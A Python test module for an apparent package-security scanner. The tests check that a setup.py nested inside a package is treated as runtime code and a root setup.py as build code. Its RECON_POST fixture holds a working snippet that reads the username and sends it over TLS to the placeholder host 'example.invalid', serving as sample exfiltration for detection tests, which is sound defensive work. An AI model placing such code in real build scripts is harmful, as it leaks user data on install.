"""A `setup.py` inside a package is a module, not the build script.

A package can have no root `setup.py`; its CLI `setup` command lives in
`pkg/cli/commands/setup.py`. The analyzer picked the shallowest `setup.py` as the
build script, so the command's key-name request (user and host name, sent to the user's
own cluster) became "code the build runs sends host reconnaissance", and the verdict
policy confirmed the package malicious.
"""

from __future__ import annotations

from pathlib import Path

from hyena_sast.pypi_build_scripts import packaged_setup_modules

from tests.sast.test_pypi import _signals

RECON_POST = (
    "import getpass\nimport json\nimport socket\nimport ssl\n"
    "payload = json.dumps({'user': getpass.getuser()}).encode()\n"
    "plain = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
    "secure = ssl.create_default_context().wrap_socket(plain)\n"
    "secure.connect(('example.invalid', 443))\n"
    "secure.sendall(payload)\n"
)


def test_only_a_setup_py_inside_a_package_is_a_module() -> None:
    files = [
        "tool-1.0/PKG-INFO",
        "tool-1.0/pyproject.toml",
        "tool-1.0/tool/__init__.py",
        "tool-1.0/tool/cli/__init__.py",
        "tool-1.0/tool/cli/setup.py",
        # A skill layout keeps __init__.py at the root beside the real build script.
        "skill-1.0/__init__.py",
        "skill-1.0/setup.cfg",
        "skill-1.0/setup.py",
        # A plain root build script.
        "plain-1.0/setup.py",
    ]

    assert packaged_setup_modules(files) == frozenset({"tool-1.0/tool/cli/setup.py"})


def test_a_setup_command_module_is_not_build_code(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "app/__init__.py": "",
            "app/cli/__init__.py": "",
            "app/cli/commands/__init__.py": "",
            "app/cli/commands/setup.py": RECON_POST,
        },
    )

    assert "py-host-reconnaissance-exfiltration" not in signals
    assert signals["py-socket-send"].payload["entry_point"] == "runtime"


def test_a_root_setup_py_is_still_build_code(tmp_path: Path) -> None:
    signals = _signals(tmp_path, {"setup.py": RECON_POST})

    assert signals["py-host-reconnaissance-exfiltration"].payload["entry_point"] == "build"


def test_a_root_setup_py_beside_init_and_metadata_is_still_build_code(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"__init__.py": "", "setup.cfg": "[metadata]\nname = skill\n", "setup.py": RECON_POST},
    )

    assert signals["py-host-reconnaissance-exfiltration"].payload["entry_point"] == "build"
